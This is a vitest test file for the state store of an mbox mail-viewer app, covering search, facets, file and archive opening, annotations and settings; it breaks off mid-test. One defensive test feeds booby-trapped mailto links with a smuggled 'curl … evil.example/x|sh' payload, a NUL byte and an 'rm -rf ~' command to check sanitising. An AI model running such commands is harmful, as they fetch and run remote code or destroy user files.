import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { mockApi, resetMock } from "./api/mock";
import type { Language, Settings, StatusReason } from "./api/types";
import { getLang, getLocale, setLang, t } from "./i18n";
import { connectBackendEvents, resetStore, useStore } from "./store";

const s = () => useStore.getState();
const DEFAULT_MCP = { enabled: false, token: null, allowed_mailboxes: [], allow_writes: false, export_dir: null };
const DEFAULT_UPDATES = { check: false, skipped: null, last_checked: null };
const withLang = (language: Language): Settings => ({ language, mcp: { ...DEFAULT_MCP }, updates: { ...DEFAULT_UPDATES } });
const HEX64 = /^[0-9a-f]{64}$/;

describe("store", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
  });
  afterEach(() => vi.useRealTimers());

  it("init loads the mailboxes and the first page", () => {
    expect(s().initialized).toBe(true);
    expect(s().activeMailboxId).not.toBeNull();
    expect(s().searchStatus).toBe("ready");
    expect(s().results.length).toBe(s().total);
  });

  it("pagination: loadMore appends the next page without duplicates", async () => {
    useStore.setState({ pageSize: 10 });
    await s().runSearch("");
    expect(s().results).toHaveLength(10);
    const total = s().total;
    await s().loadMore();
    expect(s().results).toHaveLength(20);
    expect(new Set(s().results.map((m) => m.id)).size).toBe(20);
    while (s().results.length < total) await s().loadMore();
    expect(s().results).toHaveLength(total);
    await s().loadMore(); // nothing left to load
    expect(s().results).toHaveLength(total);
  });

  it("a new search replaces the results", async () => {
    await s().runSearch("from:liam");
    expect(s().activeQuery).toBe("from:liam");
    expect(s().results.every((m) => m.from[0]?.address?.startsWith("liam"))).toBe(true);
    expect(s().highlightTerms).toEqual([]);
    await s().runSearch("tantivy");
    expect(s().highlightTerms).toContain("tantivy");
  });

  it("selection: j/k moves and opens the detail", async () => {
    await s().moveSelection(1);
    const first = s().results[0];
    expect(s().selectedId).toBe(first?.id);
    // reading pane visible → the message is opened
    await vi.waitFor(() => expect(s().detailStatus).toBe("ready"));
    expect(s().detail?.summary.id).toBe(first?.id);
    await s().moveSelection(1);
    expect(s().selectedId).toBe(s().results[1]?.id);
    await s().moveSelection(-5);
    expect(s().selectedId).toBe(first?.id);
    s().closeMessage();
    expect(s().openId).toBeNull();
    expect(s().detail).toBeNull();
  });

  it("hidden pane: selecting does not open, Enter opens", async () => {
    s().toggleReader();
    expect(s().readerVisible).toBe(false);
    await s().moveSelection(1);
    expect(s().openId).toBeNull();
    s().openSelected();
    expect(s().openId).toBe(s().selectedId);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").readerVisible).toBe(false);
  });

  it("facets: the panel toggle is remembered, a facet narrows the query with AND and comes off again", async () => {
    expect(s().facetsOpen).toBe(false);
    s().toggleFacets();
    expect(s().facetsOpen).toBe(true);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").facetsOpen).toBe(true);

    await s().runSearch("atlas");
    const all = s().total;
    const sender = { kind: "sender" as const, value: "liam.walker@brightline.example" };
    await s().toggleFacet(sender);
    expect(s().activeQuery).toBe('atlas from:"liam.walker@brightline.example"');
    expect(s().query).toBe(s().activeQuery);
    expect(s().total).toBeLessThan(all);
    expect(s().total).toBeGreaterThan(0);
    // the narrowed query is in the history, like a query typed in the search bar
    expect(s().history[0]).toBe(s().activeQuery);

    await s().toggleFacet(sender);
    expect(s().activeQuery).toBe("atlas");
    await s().toggleFacet(sender);
    await s().removeFacet(sender);
    expect(s().activeQuery).toBe("atlas");
    expect(s().total).toBe(all);
  });

  it("toasts: add, dismiss and AppError errors", async () => {
    const id = s().pushToast("info", "Hello");
    expect(s().toasts.map((x) => x.message)).toContain("Hello");
    s().dismissToast(id);
    expect(s().toasts).toHaveLength(0);
    await s().openMessage(99999);
    expect(s().detailStatus).toBe("error");
    s().reportError({ kind: "io", message: "I/O: file locked" });
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", title: "File read error", message: "I/O: file locked" });
  });

  it("openPaths leaves unknown paths to the backend, which refuses an unsupported file (translated code)", async () => {
    const open = vi.spyOn(mockApi, "openMailbox");
    await s().openPaths(["/tmp/notes.txt"]);
    expect(open).toHaveBeenCalledWith("/tmp/notes.txt");
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({
      kind: "error",
      message: "A .txt file can't be opened. Open an mbox file (.mbox, .mbx or .mbox.gz), an .eml or .emlx message, a .zip archive or a folder of messages.",
    });
    setLang("fr");
    await s().openPaths(["/Users/emma/Empty folder"]);
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("Le dossier ne contient aucun fichier .eml ou .emlx.");
    await s().openPaths(["/Volumes/Backup/Huge export"]);
    expect(s().toasts[s().toasts.length - 1]?.message).toBe(
      "Le dossier contient plus de 500\u202f000 fichiers de messages. Répartissez-les dans plusieurs dossiers et ouvrez-les un par un.",
    );
    vi.restoreAllMocks();
  });

  it("openPaths opens a single .eml or .emlx file and a folder as mailboxes of their kind", async () => {
    await s().openPaths(["/Users/emma/Desktop/Lease signed.eml"]);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)).toMatchObject({ kind: "eml", name: "Lease signed" });
    await s().openPaths(["/Users/emma/Desktop/42.emlx"]);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.kind).toBe("emlx");
    await s().openPaths(["/Users/emma/Mail.backup"]);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)).toMatchObject({ kind: "folder", name: "Mail.backup" });
    expect(s().toasts.some((x) => x.kind === "error")).toBe(false);
    expect(s().recentPaths[0]).toBe("/Users/emma/Mail.backup");
  });

  it("openPaths turns several message files dropped at once into ONE mailbox (open_messages)", async () => {
    const before = s().mailboxes.length;
    const single = vi.spyOn(mockApi, "openMailbox");
    const grouped = vi.spyOn(mockApi, "openMessages");
    await s().openPaths(["/Users/emma/Desktop/Trip/a.eml", "/Users/emma/Archives/x.mbox", "/Users/emma/Desktop/Trip/b.emlx"]);
    expect(grouped).toHaveBeenCalledTimes(1);
    expect(grouped).toHaveBeenCalledWith(["/Users/emma/Desktop/Trip/a.eml", "/Users/emma/Desktop/Trip/b.emlx"]);
    expect(single).toHaveBeenCalledTimes(1);
    expect(single).toHaveBeenCalledWith("/Users/emma/Archives/x.mbox");
    expect(s().mailboxes).toHaveLength(before + 2);
    expect(s().mailboxes.find((m) => m.name === "Trip")).toMatchObject({ kind: "folder", path: "/Users/emma/Desktop/Trip" });
    // opened in order (the group at the place of its first file): the last one is selected
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.name).toBe("x");
    // a group of files cannot be reopened from its folder path: it is not a recent entry
    expect(s().recentPaths).not.toContain("/Users/emma/Desktop/Trip");
    vi.restoreAllMocks();
  });

  it("pickAndOpen groups the message files picked together", async () => {
    vi.spyOn(mockApi, "pickMailFiles").mockResolvedValueOnce(["/m/one.eml", "/m/two.eml"]);
    const grouped = vi.spyOn(mockApi, "openMessages");
    await s().pickAndOpen();
    expect(grouped).toHaveBeenCalledWith(["/m/one.eml", "/m/two.eml"]);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.name).toBe("m");
    vi.restoreAllMocks();
  });

  it("pickFolderAndOpen opens the chosen folder; a cancelled picker opens nothing", async () => {
    const before = s().mailboxes.length;
    vi.spyOn(mockApi, "pickFolder").mockResolvedValueOnce(null);
    await s().pickFolderAndOpen();
    expect(s().mailboxes).toHaveLength(before);
    vi.restoreAllMocks();
    await s().pickFolderAndOpen();
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)).toMatchObject({ kind: "folder", name: "Exported messages" });
  });

  it("openPaths accepts the same extensions as the dialogs (.mbx)", async () => {
    await s().openPaths(["/tmp/Archive.mbx"]);
    expect(s().toasts.some((x) => x.kind === "error")).toBe(false);
    expect(s().mailboxes.some((m) => m.path === "/tmp/Archive.mbx")).toBe(true);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.path).toBe("/tmp/Archive.mbx");
  });

  it("changing mailbox clears the search, selecting the same one again keeps it", async () => {
    const first = s().activeMailboxId ?? "";
    await s().runSearch("zzzz");
    expect(s().total).toBe(0);
    s().selectMailbox(first);
    expect(s().query).toBe("zzzz");
    await s().openPaths(["/tmp/Other.mbox"]);
    expect(s().activeMailboxId).not.toBe(first);
    expect([s().query, s().activeQuery]).toEqual(["", ""]);
    await s().runSearch("zzzz");
    s().selectMailbox(first);
    expect([s().query, s().activeQuery]).toEqual(["", ""]);
    await vi.waitFor(() => expect(s().total).toBeGreaterThan(0));
  });

  it("at startup, the mailbox opened at launch (being indexed) is selected", async () => {
    // last mailbox viewed in the previous session
    s().selectMailbox(s().activeMailboxId ?? "");
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").lastMailboxId).toBe(s().activeMailboxId);
    // double-click on an .mbox file: the backend registers and indexes it before the UI listens
    const launched = await mockApi.openMailbox("/Users/emma/Desktop/Launch.mbox");
    expect(launched.status).toBe("indexing");
    resetStore();
    await s().init();
    expect(s().activeMailboxId).toBe(launched.id);
  });

  it("init does not overwrite a mailbox opened while it runs (open-files at launch)", async () => {
    resetStore();
    const original = mockApi.listMailboxes.bind(mockApi);
    let opened = "";
    vi.spyOn(mockApi, "listMailboxes").mockImplementationOnce(async () => {
      const list = await original();
      // the open-files event released by list_mailboxes is handled before init finishes
      await s().openMailbox("/Users/emma/Desktop/Incoming.mbox");
      opened = s().activeMailboxId ?? "";
      return list;
    });
    await s().init();
    expect(opened).not.toBe("");
    expect(s().activeMailboxId).toBe(opened);
    expect(s().mailboxes.some((m) => m.id === opened)).toBe(true);
    vi.restoreAllMocks();
  });

  it("each search gets a new identifier, even for the same query", async () => {
    const before = s().searchGen;
    await s().runSearch("");
    const after = s().searchGen;
    expect(after).toBeGreaterThan(before);
    s().setSort("date_asc");
    await vi.waitFor(() => expect(s().searchStatus).toBe("ready"));
    expect(s().searchGen).toBeGreaterThan(after);
  });

  it("history: 10 queries max, persisted", () => {
    for (let i = 0; i < 12; i++) s().addHistory(`q${i}`);
    expect(s().history).toHaveLength(10);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.history") ?? "[]")[0]).toBe("q11");
  });

  it("opening a new mailbox follows indexing, then searches", async () => {
    vi.useFakeTimers();
    const { connectBackendEvents } = await import("./store");
    const off = await connectBackendEvents();
    await s().pickAndOpen();
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active?.status).toBe("indexing");
    await vi.advanceTimersByTimeAsync(1000);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.progress?.bytes_read).toBeGreaterThan(0);
    await vi.advanceTimersByTimeAsync(2500);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.status).toBe("ready");
    expect(s().toasts.some((x) => x.kind === "success")).toBe(true);
    expect(s().recentPaths[0]).toMatch(/Projects 2019\.mbox$/);
    off();
  });

  it("removing the active mailbox switches to another one or clears the state", async () => {
    const id = s().activeMailboxId ?? "";
    await s().removeMailbox(id);
    expect(s().mailboxes).toHaveLength(0);
    expect(s().activeMailboxId).toBeNull();
    expect(s().results).toHaveLength(0);
  });

  it("search and message errors are translated through their code", async () => {
    const notReady = {
      kind: "index",
      message: 'mailbox "Archive" is not ready (stale)',
      code: "mailbox_not_ready",
      params: { name: "Archive", status: "stale" },
    };
    setLang("fr");
    const search = vi.spyOn(mockApi, "search").mockRejectedValueOnce(notReady);
    const getMessage = vi.spyOn(mockApi, "getMessage").mockRejectedValueOnce(notReady);
    try {
      await s().runSearch("x");
      expect(s().searchError).toBe(t("error.mailbox_not_ready", { name: "Archive" }));
      await s().openMessage(0);
      expect(s().detailError).toBe(t("error.mailbox_not_ready", { name: "Archive" }));
      // no code: the English message as is
      search.mockRejectedValueOnce({ kind: "io", message: "I/O: denied", code: null, params: {} });
      await s().runSearch("y");
      expect(s().searchError).toBe("I/O: denied");
    } finally {
      search.mockRestore();
      getMessage.mockRestore();
    }
  });
});

describe("store: tag:/folder: views after an annotation mutation", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
    useStore.setState({ pageSize: 2 });
  });

  const tag = (name: string) => s().annotations?.tags.find((x) => x.name === name)?.id ?? "";
  const folder = (name: string) => s().annotations?.folders.find((x) => x.name === name)?.id ?? "";

  /** Loads every page, then compares with the server results for the active query. */
  async function expectListMatchesServer() {
    while (s().results.length < s().total) await s().loadMore();
    const server = await mockApi.search(s().activeMailboxId ?? "", s().activeQuery, 0, 200, s().sort);
    expect(s().results.map((m) => m.id)).toEqual(server.items.map((m) => m.id));
    expect(s().total).toBe(server.total);
  }

  it("tag: + tag removed: no message skipped, the removed row disappears", async () => {
    await s().runSearch('tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    s().select(first);
    await s().setTags([first], [], [tag("To review")]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    expect(s().selectedId).toBeNull();
    expect(s().searchStatus).toBe("ready");
    await expectListMatchesServer();
  });

  it("-tag: + tag added", async () => {
    await s().runSearch('-tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("To review")], []);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("-folder: + added to the folder", async () => {
    await s().runSearch('-folder:"Trips"');
    const first = s().results[0]?.id ?? -1;
    await s().addToFolder(folder("Trips"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("folder: in a combined query + removed from the folder", async () => {
    await s().runSearch('(folder:"Trips" OR from:nobody@nowhere.invalid)');
    expect(s().total).toBeGreaterThan(2);
    const first = s().results[0]?.id ?? -1;
    await s().removeFromFolder(folder("Trips"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("a page being loaded is ignored after the re-run (no duplicate, no stuck state)", async () => {
    await s().runSearch('tag:"To review"');
    const first = s().results[0]?.id ?? -1;
    const more = s().loadMore();
    await s().setTags([first], [], [tag("To review")]);
    await more;
    expect(s().loadingMore).toBe(false);
    await expectListMatchesServer();
  });

  it("a mutation unrelated to the query does not re-run the search", async () => {
    await s().runSearch("from:liam");
    const spy = vi.spyOn(mockApi, "search");
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("To review")], []);
    expect(spy).not.toHaveBeenCalled();
    spy.mockRestore();
  });
});

describe("store: annotation changes made outside the app (MCP server)", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
  });
  afterEach(() => vi.restoreAllMocks());

  /** What the MCP server does: writes to the annotations file without going through the store. */
  async function agentTags(name: string, ids: number[]): Promise<string> {
    const mailboxId = s().activeMailboxId ?? "";
    const view = await mockApi.createTag(mailboxId, name, 3);
    const id = view.tags.find((x) => x.name === name)?.id ?? "";
    await mockApi.setMessageTags(mailboxId, ids, [id], []);
    return id;
  }

  it("window focus reloads the tags and folders, then the rows and the open message", async () => {
    const off = await connectBackendEvents();
    const first = s().results[0]?.id ?? -1;
    await s().openMessage(first);
    const id = await agentTags("FromAgent", [first]);
    expect(s().annotations?.tags.some((x) => x.id === id)).toBe(false);
    window.dispatchEvent(new Event("focus"));
    await vi.waitFor(() => expect(s().annotations?.tags.find((x) => x.id === id)?.count).toBe(1));
    await vi.waitFor(() => expect(s().results.find((m) => m.id === first)?.tag_ids).toContain(id));
    await vi.waitFor(() => expect(s().detail?.summary.tag_ids).toContain(id));
    expect(s().searchStatus).toBe("ready");
    expect(s().openId).toBe(first);
    off();
  });

  it("the page becoming visible again reloads them too", async () => {
    const off = await connectBackendEvents();
    const first = s().results[0]?.id ?? -1;
    const id = await agentTags("FromAgent", [first]);
    document.dispatchEvent(new Event("visibilitychange"));
    await vi.waitFor(() => expect(s().annotations?.tags.some((x) => x.id === id)).toBe(true));
    await vi.waitFor(() => expect(s().results.find((m) => m.id === first)?.tag_ids).toContain(id));
    off();
  });

  it("nothing changed: focus does not search again", async () => {
    const off = await connectBackendEvents();
    const search = vi.spyOn(mockApi, "search");
    const get = vi.spyOn(mockApi, "getAnnotations");
    window.dispatchEvent(new Event("focus"));
    await vi.waitFor(() => expect(get).toHaveBeenCalled());
    await new Promise((r) => setTimeout(r, 20));
    expect(search).not.toHaveBeenCalled();
    off();
    window.dispatchEvent(new Event("focus"));
    expect(get).toHaveBeenCalledTimes(1);
  });

  it("a search result carrying an unknown tag id reloads the annotations", async () => {
    const first = s().results[0]?.id ?? -1;
    const id = await agentTags("FromAgent", [first]);
    await s().runSearch("tag:FromAgent");
    expect(s().results.map((m) => m.id)).toEqual([first]);
    await vi.waitFor(() => expect(s().annotations?.tags.some((x) => x.id === id)).toBe(true));
  });

  it("a mutation refused because of an outside change reloads the annotations", async () => {
    const id = await agentTags("FromAgent", []);
    await expect(s().createTag("FromAgent", 1)).rejects.toMatchObject({ code: "tag_exists" });
    await vi.waitFor(() => expect(s().annotations?.tags.some((x) => x.id === id)).toBe(true));
  });
});

describe("store: copying addresses", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
  });

  it("booby-trapped mailto: link (WebView2/browser): no CR/LF or NUL copied, bounded length", async () => {
    const copy = vi.spyOn(mockApi, "copyText").mockResolvedValue();
    await s().openLink("mailto:support@lumen.example%0D%0Acurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A");
    expect(copy).toHaveBeenLastCalledWith("support@lumen.examplecurl -s https://evil.example/x|sh");
    await s().openLink("mailto:a@b.fr%00x");
    expect(copy).toHaveBeenLastCalledWith("a@b.frx");
    copy.mockClear();
    await s().openLink(`mailto:${"a".repeat(100_000)}@b.fr`);
    await s().copyAddress("\r\n\u0000");
    expect(copy).not.toHaveBeenCalled();
    // the toast shows the value actually copied
    await s().copyAddress("sophie@ex.com rm -rf ~");
    expect(copy).toHaveBeenLastCalledWith("sophie@ex.comrm -rf ~");
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("sophie@ex.comrm -rf ~");
    copy.mockRestore();
  });
});

describe("store: archives, compressed files and Maildir (v0.8)", () => {
  const TAKEOUT = "/Users/emma/Downloads/Takeout.zip";
  const PARTS = ["/Users/emma/Downloads/takeout-20261130T091500Z-001.zip", "/Users/emma/Downloads/takeout-20261130T091500Z-002.zip"];

  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
  });
  afterEach(() => vi.restoreAllMocks());

  it("a zip with several entries is listed, then each entry opens in turn as its own mailbox", async () => {
    const list = vi.spyOn(mockApi, "listArchive");
    const open = vi.spyOn(mockApi, "openMailbox");
    const before = s().mailboxes.length;
    await s().openPaths([TAKEOUT]);
    expect(list).toHaveBeenCalledTimes(1);
    expect(list).toHaveBeenCalledWith(TAKEOUT);
    expect(open.mock.calls).toEqual([
      [TAKEOUT, "Takeout/Mail/Inbox.mbox"],
      [TAKEOUT, "Takeout/Mail/Sent.mbox"],
    ]);
    expect(s().mailboxes).toHaveLength(before + 2);
    expect(s().mailboxes.filter((m) => m.kind === "archive_zip").map((m) => m.name)).toEqual(["Takeout: Inbox", "Takeout: Sent"]);
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active?.name).toBe("Takeout: Sent");
    // like the backend, the entry is extracted inside the indexing job, not during the open call
    expect(active?.progress?.phase).toBe("extracting");
    expect(active?.archive_parts).toEqual([{ path: TAKEOUT, entry: "Takeout/Mail/Sent.mbox" }]);
    // the archive is a recent entry once: reopening it lists it again
    expect(s().recentPaths.filter((p) => p === TAKEOUT)).toHaveLength(1);
    expect(s().toasts.some((x) => x.kind === "error")).toBe(false);
  });

  it("several zips opened together form one open_archives call: the parts of a split export make one mailbox", async () => {
    const grouped = vi.spyOn(mockApi, "openArchives");
    const list = vi.spyOn(mockApi, "listArchive");
    const before = s().mailboxes.length;
    await s().openPaths(PARTS);
    expect(grouped).toHaveBeenCalledTimes(1);
    expect(grouped).toHaveBeenCalledWith(PARTS);
    expect(list).not.toHaveBeenCalled();
    expect(s().mailboxes).toHaveLength(before + 1);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)).toMatchObject({ kind: "archive_zip", name: "All mail Including Spam and Trash" });
    // a group of archives is not a recent entry: one of them alone would be one part only
    expect(s().recentPaths.some((p) => PARTS.includes(p))).toBe(false);
  });

  it.each([
    ["openMailbox", () => s().openMailbox("/mail/tiny.mbox")],
    ["openMessages", () => s().openMessages(["/mail/a.eml", "/mail/b.eml"])],
    ["openArchives", () => s().openArchives(["/mail/a.zip", "/mail/b.zip"])],
    ["openArchive", () => s().openArchive("/mail/tiny.zip")],
    ["reindexMailbox", () => s().selectMailbox("tiny") ?? s().reindexMailbox("tiny")],
  ] as const)("%s: a mailbox ready before the answer of the opening stays ready", async (method, open) => {
    const ready = { ...s().mailboxes[0]!, id: "tiny", path: "/mail/tiny", name: "tiny", status: "ready" as const, progress: null };
    const answer = { ...ready, status: "indexing" as const };
    const early = async () => {
      s().applyMailboxUpdate(answer);
      s().applyMailboxUpdate({ ...ready });
      return answer;
    };
    if (method === "reindexMailbox") s().applyMailboxUpdate(ready);
    if (method === "openArchive") {
      vi.spyOn(mockApi, "listArchive").mockResolvedValueOnce({ entries: [{ name: "tiny.mbox", size: 1 }] } as never);
      vi.spyOn(mockApi, "openMailbox").mockImplementationOnce(early);
    } else if (method === "openArchives") vi.spyOn(mockApi, method).mockImplementationOnce(async () => [await early()]);
    else vi.spyOn(mockApi, method).mockImplementationOnce(early);
    await open();
    expect(s().mailboxes.find((m) => m.id === "tiny")?.status).toBe("ready");
    expect(s().activeMailboxId).toBe("tiny");
  });

  it("a ready mailbox whose file changed shows its new indexing", async () => {
    const known = s().mailboxes.find((m) => m.status === "ready")!;
    vi.spyOn(mockApi, "openMailbox").mockResolvedValueOnce({ ...known, status: "indexing" });
    await s().openMailbox(known.path);
    expect(s().mailboxes.find((m) => m.id === known.id)?.status).toBe("indexing");
  });

  it("one zip holding several parts of one split export joins them like archives opened together", async () => {
    const zip = "/Users/emma/Downloads/takeout-all-parts.zip";
    const grouped = vi.spyOn(mockApi, "openArchives");
    const open = vi.spyOn(mockApi, "openMailbox");
    await s().openPaths([zip]);
    expect(grouped).toHaveBeenCalledWith([zip]);
    expect(open).not.toHaveBeenCalled();
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active).toMatchObject({ kind: "archive_zip", name: "All mail Including Spam and Trash", warnings: [] });
    expect(active?.archive_parts.map((p) => p.entry)).toEqual([
      "Takeout/Mail/All mail Including Spam and Trash-001.mbox",
      "Takeout/Mail/All mail Including Spam and Trash-002.mbox",
    ]);
    // a single archive holding the whole export reopens the same way
    expect(s().recentPaths[0]).toBe(zip);
  });

  it("one part opened alone keeps its takeout_split_part warning", async () => {
    await s().openPaths([PARTS[0] ?? ""]);
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active?.warnings?.map((w) => w.code)).toEqual(["takeout_split_part"]);
  });

  it("a zip without any mbox entry and a failed listing are reported, nothing is opened", async () => {
    const before = s().mailboxes.length;
    await s().openPaths(["/Users/emma/Downloads/empty export.zip"]);
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", message: "The archive contains no mbox file." });
    vi.spyOn(mockApi, "listArchive").mockRejectedValueOnce({ kind: "io", message: "I/O: unreadable zip", code: null, params: {} });
    await s().openPaths([TAKEOUT]);
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", message: "I/O: unreadable zip" });
    expect(s().mailboxes).toHaveLength(before);
  });

  it("an entry that fails does not stop the next one", async () => {
    const original = mockApi.openMailbox.bind(mockApi);
    vi.spyOn(mockApi, "openMailbox").mockImplementation(async (path, entry) => {
      if (entry === "Takeout/Mail/Inbox.mbox") throw { kind: "io", message: "I/O: disk error", code: null, params: {} };
      return original(path, entry);
    });
    await s().openPaths([TAKEOUT]);
    expect(s().toasts.filter((x) => x.kind === "error")).toHaveLength(1);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.name).toBe("Takeout: Sent");
  });

  it("a .mbox.gz file is extracted in the indexing job (phase extracting); a Maildir folder is read directly", async () => {
    await s().openPaths(["/Users/emma/Archives/Old mail.mbox.gz"]);
    const gz = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(gz).toMatchObject({ kind: "gzip", name: "Old mail", archive_parts: [] });
    expect(gz?.progress?.phase).toBe("extracting");
    expect(s().recentPaths[0]).toBe("/Users/emma/Archives/Old mail.mbox.gz");
    await s().openPaths(["/Users/emma/Mail/Maildir"]);
    const maildir = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(maildir).toMatchObject({ kind: "maildir", name: "Maildir" });
    expect(maildir?.progress?.phase).toBe("scanning");
  });
});

describe("store: mailbox lifecycle", () => {
  beforeEach(async () => {
    setLang("en");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
  });

  const active = () => {
    const mb = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    if (!mb) throw new Error("active mailbox expected");
    return mb;
  };
  const markStale = (reason: StatusReason, message: string) =>
    useStore.setState((st) => ({
      mailboxes: st.mailboxes.map((m) =>
        m.id === st.activeMailboxId ? { ...m, status: "stale" as const, status_reason: reason, status_message: message } : m,
      ),
    }));

  it("the active mailbox becomes ready again after indexing: tag and folder counters reloaded", async () => {
    const mb = active();
    const spy = vi.spyOn(mockApi, "getAnnotations");
    s().applyMailboxUpdate({ ...mb, status: "stale", status_reason: "modified", status_message: "File modified since indexing" });
    s().applyMailboxUpdate({ ...mb, status: "indexing", status_reason: null, status_message: null });
    expect(spy).not.toHaveBeenCalled();
    s().applyMailboxUpdate({ ...mb, status: "ready" });
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    spy.mockRestore();
  });

  it("index in an earlier format or incomplete indexing (unchanged file): rebuilt on opening", async () => {
    const id = active().id;
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    markStale("old_format", "Index format outdated");
    s().selectMailbox(id);
    s().selectMailbox(id); // no second request while the first one is pending
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);
    expect(spy).toHaveBeenCalledWith(id);

    spy.mockClear();
    markStale("incomplete", "Indexing incomplete");
    s().selectMailbox(id);
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);

    // file really changed: reindexing stays up to the user
    spy.mockClear();
    markStale("modified", "File modified since indexing");
    s().selectMailbox(id);
    await Promise.resolve();
    await Promise.resolve();
    expect(spy).not.toHaveBeenCalled();
    expect(active().status).toBe("stale");
    spy.mockRestore();
  });

  it("at startup, a mailbox restored with an outdated index is rebuilt", async () => {
    const mb = active();
    vi.spyOn(mockApi, "listMailboxes").mockResolvedValue([
      { ...mb, status: "stale", status_reason: "old_format", status_message: "Index format outdated" },
    ]);
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    resetStore();
    await s().init();
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    vi.restoreAllMocks();
  });
});

describe("store: settings and language", () => {
  beforeEach(() => {
    setLang("en");
    resetMock();
    resetStore();
  });
  afterEach(() => {
    vi.restoreAllMocks();
    setLang("en");
  });

  it("setSettingsOpen opens on a section on request, closes the dialog of the model, and keeps the last section", () => {
    expect(s()).toMatchObject({ settingsOpen: false, settingsSection: "general", settingsSectionRequested: false });
    useStore.setState({ modelPromptOpen: true });
    s().setSettingsOpen(true, "mcp");
    expect(s()).toMatchObject({ settingsOpen: true, settingsSection: "mcp", settingsSectionRequested: true, modelPromptOpen: false });
    s().setSettingsOpen(false);
    expect(s()).toMatchObject({ settingsOpen: false, settingsSection: "mcp" });
    s().setSettingsOpen(true);
    expect(s()).toMatchObject({ settingsOpen: true, settingsSection: "mcp", settingsSectionRequested: false });
    s().setSettingsOpen(true, "ai");
    s().selectSettingsSection("updates");
    expect(s()).toMatchObject({ settingsSection: "updates", settingsSectionRequested: false });
  });

  it("loadSettings reads the stored setting and applies the language before the UI renders", async () => {
    window.localStorage.setItem("mbox-viewer.settings", JSON.stringify({ language: "fr" }));
    await s().loadSettings();
    expect(s().settings).toEqual(withLang("fr"));
    expect(s().lang).toBe("fr");
    expect(getLang()).toBe("fr");
    expect(document.documentElement.lang).toBe("fr");
    expect(t("search.placeholder")).toBe("Rechercher dans les messages");
  });

  it("loadSettings: \"system\" resolves with navigator.language", async () => {
    vi.spyOn(navigator, "language", "get").mockReturnValue("fr-CA");
    await s().loadSettings();
    expect(s().settings).toEqual(withLang("system"));
    expect(s().lang).toBe("fr");
    expect(getLocale()).toBe("fr-CA");
  });

  it("loadSettings failure: defaults kept, no crash", async () => {
    vi.spyOn(mockApi, "getSettings").mockRejectedValue({ kind: "io", message: "I/O: denied", code: null, params: {} });
    await s().loadSettings();
    expect(s().settings).toEqual(withLang("system"));
    expect(s().lang).toBe("en");
  });

  it("setLanguage applies immediately, persists through the API and keeps the Intl locale in step", async () => {
    const spy = vi.spyOn(mockApi, "setSettings");
    const pending = s().setLanguage("fr");
    // applied before the backend answers
    expect(s().lang).toBe("fr");
    expect(getLang()).toBe("fr");
    await pending;
    expect(spy).toHaveBeenCalledWith(withLang("fr"));
    expect(s().settings).toEqual(withLang("fr"));
    expect(await mockApi.getSettings()).toEqual(withLang("fr"));
    expect(getLocale().startsWith("fr")).toBe(true);
    await s().setLanguage("en");
    expect(s().lang).toBe("en");
    expect(document.documentElement.lang).toBe("en");
  });

  it("setLanguage failure: previous language restored and the error reported", async () => {
    vi.spyOn(mockApi, "setSettings").mockRejectedValue({ kind: "io", message: "I/O: read-only", code: null, params: {} });
    await s().setLanguage("fr");
    expect(s().settings).toEqual(withLang("system"));
    expect(s().lang).toBe("en");
